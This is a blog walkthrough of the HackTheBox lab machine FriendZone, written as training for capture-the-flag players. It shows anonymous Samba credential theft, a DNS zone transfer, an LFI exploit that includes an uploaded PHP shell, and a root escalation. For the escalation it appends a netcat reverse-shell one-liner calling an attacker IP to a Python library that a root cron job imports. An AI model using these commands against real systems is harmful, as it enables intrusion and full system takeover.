---
title: "Hackthebox FriendZone Walkthrough"
description: "Hackthebox FriendZone Walkthrough"
date: 2026-12-21 00:00:00 +0530
categories: [Walkthrough]
tags: [hackthebox,FriendZone,Walkthrough,Linux]
image :
    path : /assets/img/friendzone/banner.png
---

- FriendZone is a Linux Easy Level Machine . i pull credentials from an open samba share , use a dns zone transfer to find the admin subdomain , abuse an LFI in the dashboard to run a php shell uploaded through a writable share , grab database creds for friend , and finally hijack a writable python library imported by a root cron script .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- i started with a simple nmap scan and listed the samba shares . the general share was readable and held a creds file .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/FriendZone]
└─$ smbclient -N //10.129.3.129/general
smb: \> mget creds.txt
```

```
creds for the admin THING:
admin:WORKWORKHhallelujah@#
```

- a dns zone transfer against friendzone.red revealed the administrator1 , hr and uploads subdomains .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/FriendZone]
└─$ dig axfr @10.129.3.129 friendzone.red
administrator1.friendzone.red. 604800 IN A	127.0.0.1
uploads.friendzone.red.	604800	IN	A	127.0.0.1
```

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- the admin creds logged into the panel on administrator1.friendzone.red . the dashboard loads pages with a pagename parameter , which is a classic php LFI . i confirmed it by reading login.php through a php filter wrapper .

![](/assets/img/friendzone/20260622121905.png)

```
https://administrator1.friendzone.red/dashboard.php?image_id=a.jpg&pagename=php://filter/convert.base64-encode/resource=login
```

- the Development samba share allows anonymous write and maps to /etc/Development on disk . i uploaded a php shell there , then included it through the LFI to catch a reverse shell as www-data .

```
smb: \> put shell.php
```

![](/assets/img/friendzone/20260622124920.png)

```
www-data@FriendZone:/$ whoami
www-data
```

- a config file in the web root leaked the friend database password , which was also friend's ssh password .

```
www-data@FriendZone:/var/www$ cat mysql_data.conf
db_user=friend
db_pass=Agpyu12!0.213$
```

```
www-data@FriendZone:/$ su friend
friend@FriendZone:~$ cat user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- pspy showed a root cron job running /opt/server_admin/reporter.py every minute . the script imports the os module , and friend had write access to the system os.py library , so i appended a reverse shell to it .

```
friend@FriendZone:/tmp$ ./pspy64
2026/06/22 10:44:01 CMD: UID=0  PID=52568  | /usr/bin/python /opt/server_admin/reporter.py
```

```
import os
os.system('rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc 10.10.16.93 1234 >/tmp/f')
```

- when the cron ran as root it imported my poisoned os.py and gave me a root shell .

```
root@FriendZone:~# cat /root/root.txt
```

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------

I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
